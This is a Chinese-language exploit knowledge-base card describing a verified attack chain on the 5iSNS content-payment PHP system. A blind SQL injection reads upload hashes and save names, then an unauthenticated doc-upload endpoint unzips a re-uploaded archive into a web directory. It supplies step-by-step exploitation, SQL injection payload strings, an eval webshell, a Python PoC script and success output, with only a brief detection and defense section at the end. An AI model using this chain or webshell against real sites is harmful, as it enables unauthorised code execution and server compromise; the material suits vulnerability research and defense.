---
id: web-generic-file-upload-5isns-doc-sha1-reupload-xn-unzip-docview-getshell
title: 5iSNS 内容付费系统组合链：前台文档 zip 不可直接利用 → SQL 盲注读 5isns_file.sha1 与 file.savename → 无鉴权 doc-upload 重传与 savename 同名 zip 触发 xn_unzip 解压到 upload/docview/<savename>/ getshell
type: scenario
domain: web
path: web/generic/file-upload
technique: 5isns-doc-sha1-savename-reupload-xn-unzip-docview-getshell
tags:
- php
- file-upload
- zip
- unzip
- getshell
- 5isns
- blind-sqli
- savename
- sha1
- combined-chain
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1315
  verified_at: '2026-12-15T23:54:10+08:00'
  notes: 已对照原文全篇与 3 张截图核对：db_cond_to_sqladd 嵌套数组键注入（id[test]=1 → 内层键直接拼接）、前台 zip 上传入库（allowtype=attach）与审核前信息可见、doc.php action=upload 的 time 过期校验绕过、按 sha1 查 doccon/file 得 savename 后 xn_unzip(ZipArchive::extractTo) 解压到 upload/docview/<savename>/、exp 中 get_sha1/upload_shell_dir/main 流程与图03的输出均一致；dedup 仅自匹配，其余候选均 new 非同链；已修正变体与关联中的失效 wikilink 指向既有同函数注入卡；无 CVE/版本设置，无 sources 字段，domain=web 与 path 第一段一致。
url: /docs/web/generic/file-upload/web-generic-file-upload-5isns-doc-sha1-reupload-xn-unzip-docview-getshell/
draft: false
kb_aliases:
- 5iSNS 组合漏洞 Getshell
- 压缩包上传 x 解压接口 组合链
- doc-upload sha1 savename 解压
- xn_unzip docview getshell
- 文档上传 审核前入库 信息泄露
---

## 一句话结论

5iSNS 前台只允许上传压缩包且文档需审核、解压接口又按数据库里的 `savename` 拼路径，无法直接 getshell；但未审核的上传记录已入库，先用 SQL 注入盲注读出 `5isns_file.sha1` 与对应 `savename`，再向无需鉴权的 `doc-upload` 接口用同一文件名和 sha1 重传同名 zip，使 `move_uploaded_file` 把包放进 `upload/docview/<savename>.zip` 后立即 `xn_unzip` 解压到 `upload/docview/<savename>/`，访问其中 `shell.php` 即执行。

## 原理

- **上传 zip 不直接可利用**：前台注册无限制，文档上传允许 zip/rar（`allowtype=attach`），文件存到 `upload_path.attach/day`，文档需管理员审核——前台看不到链接，但上传信息（标题、sha1、savename、ext 等）已经写入 `doccon`/`file`/`5isns_file` 表；压缩包本身不在可解压的 docview 路径。
- **解压接口**：`app/index/controller/doc.php` 的 `action=upload`（路由 `/doc-upload`，前台无需用户权限）中：
  - `$data['file']=$_FILES['file']`；`$data['time']`、`$data['sha1']` 来自 `param()`（等同 `$_REQUEST`）；
  - 过期判断 `if($time-intval($time1)>60)`——只要请求带上足够大的 time（如 159999999999）使差不大于 60 即进入处理分支；
  - `$tmpname = $data['file']['name']; $tmpurl = $conf['upload_url'].'docview/'.$tmpname;` 文件名可控，`!file_exists($tmpurl)` 时 `move_uploaded_file(...)` 把上传文件写入 `docview/<tmpname>`；
  - 随后 `db_find_one('doccon', array('sha1'=>$data['sha1']))` → `db_find_one('file', array('id'=>$info['fileid']))` → `$name = str_replace('.'.$fileinfo['ext'], '', $fileinfo['savename'])` → `xn_unzip($conf['upload_path'].'docview/'.$name.'.zip', $conf['upload_path'].'docview/'.$name.'/')`，`xn_unzip` 用 `ZipArchive::extractTo` 直接解压。
- **为什么要先 SQL 注入**：解压的文件名与来源路径均由 `sha1` 查库得到的 `savename` 决定，攻击者不知道之前上传 zip 的 sha1 与 savename（前台不显示）。
- **组合**：SQL 注入（`db_cond_to_sqladd` 嵌套数组键，经 `/api-focus?val[...]=1` 时间盲注）读出 `5isns_file` 的 `sha1` 与 `file` 表的 `savename`（如 `2_19d7e6d98357bf757105c9f6e9962853`）；本地制作同名 `<savename>.zip`（内含 `shell.php`），POST 到 `/doc-upload?time=<大数>&sha1=<sha1>` 并让 multipart filename 为 `<savename>.zip`：`move_uploaded_file` 落地 `upload/docview/<savename>.zip` 后 `xn_unzip` 将其解压到 `upload/docview/<savename>/shell.php`——Web 可访问、PHP 解析。

## 触发条件

- 目标为 5iSNS 内容付费系统对应版本：前台可注册、可上传 zip/rar 文档；`doc.php` 的 upload 动作无需权限且 `time` 过期校验可绕过；`xn_unzip`/`ZipArchive::extractTo` 可用。
- 上传的文档记录（含 sha1、savename）在审核前已写入数据库且可通过 SQL 注入读出。
- 上传目录 `upload/docview/` Web 可访问且解析 `.php`（攻击者可用 `$_FILES['file']['name']` 控制落盘名）。
- 能完成时间盲注（sleep 可用、响应延迟可观察）。

## 利用步骤

1. 注册普通用户，在前台文档发布页上传一个 zip（如 `shell.php.zip`），提交后无需等待审核。
2. 用 `db_cond_to_sqladd` 嵌套数组键注入（`?val[ and if(ascii(substr((select sha1 from 5isns_file where name in (0x<hex文件名>)),i,1)) in (ord(x)),sleep(3),0)--+]=1`）按位盲注出该记录的 `sha1`。
3. 同样方式盲注出 `file` 表的 `savename`（如 `2_19d7e6d98357bf757105c9f6e9962853`），去掉 `.zip` 后的名字记为 `<name>`。
4. 本地创建 `<name>.zip`，内含 `shell.php`（内容 `<?php @eval($_POST[1]);?>`）。
5. POST `http://target/doc-upload?time=159999999999&sha1=<sha1>`，multipart 中文件字段名为 `file`、filename 设为 `<name>.zip`，上传该 zip：服务端将其写入 `upload/docview/<name>.zip`，并按 sha1 查出 savename=`<name>` 后 `xn_unzip` 解压到 `upload/docview/<name>/`。
6. 访问 `http://target/upload/docview/<name>/shell.php`，POST `1=phpinfo();` 验证执行后继续操作。

## PoC

```python
# 关键步骤示意
sha1 = get_sha1(root_url, hex_title, payload, headers)      # 时间盲注取 sha1
shell_dir = get_shell_dir(root_url, hex_title, payload, headers)  # 时间盲注取 savename

filename = shell_dir + '.zip'
os.system('echo "<?php @eval($_POST[1]);?>" > shell.php && zip %s shell.php' % filename)

exp_url = root_url + '/doc-upload?time=%s&sha1=%s' % ('159999999999', sha1)
s = requests.post(url=exp_url, files={"file": open(filename, 'rb'), "file_name": (None, "testssss")})

shell_url = root_url + '/upload/docview/' + shell_dir + '/shell.php'
s = requests.post(url=shell_url, data={'1': 'phpinfo();'})
if 'phpinfo' in s.text:
    print('attack success!')
```

```text
# 成功回显示例
http://127.0.0.1:9999/upload/docview/2_19d7e6d98357bf757105c9f6e9962853/shell.php
attack success!
```

## 变体与关联

- 变体：若 `file_exists($tmpurl)` 为真，换一个不同的 filename 即可进入 move_uploaded_file 分支（同时保证该名与 savename 一致：可先删除/换大小写或另找记录）；sha1 也可用布尔/报错盲注替代时间盲注。
- 关联：[[web-php-sqli-zzzcms-sms-list-db-delete-nested-array-key]]（同一 db_cond_to_sqladd 嵌套数组键注入原语的既有卡，ZzzCMS 入口，本链用其变体经 api-focus 时间盲注读 sha1）、[[web-generic-file-upload-zzzphp-upfolder-zip-autounzip-getshell]]（另一 zip 自解压组合链）、[[web-generic-file-upload-opensns-admin-theme-zip-upload-webshell]]。
- 边界：文档记录在审核前不入库、doc-upload 需登录/严格 token 校验、解压目标不在 Web 可访问目录、上传目录禁解析 PHP 时链不成立。

## 检测与防御

- 检测：同一账号先上传 zip 后紧接着大量 `/api-focus` 时间盲注请求；随后 `/doc-upload` 出现与既有 savename 同名的 zip 并访问 `upload/docview/<名>/<x>.php`；`upload/docview/` 目录新增可执行脚本；请求含 `time=` 超大值。
- 防御：SQL 注入修复（db_cond_to_sqladd 内层键白名单/参数化）；doc-upload 接口加鉴权与 token 校验、`time` 用服务端签发不可伪造；解压前校验 zip 内容（拒绝脚本/符号链接/路径穿越）并解压到非 Web 目录；上传目录禁止脚本执行；审核通过前不把记录关联到可解压路径。
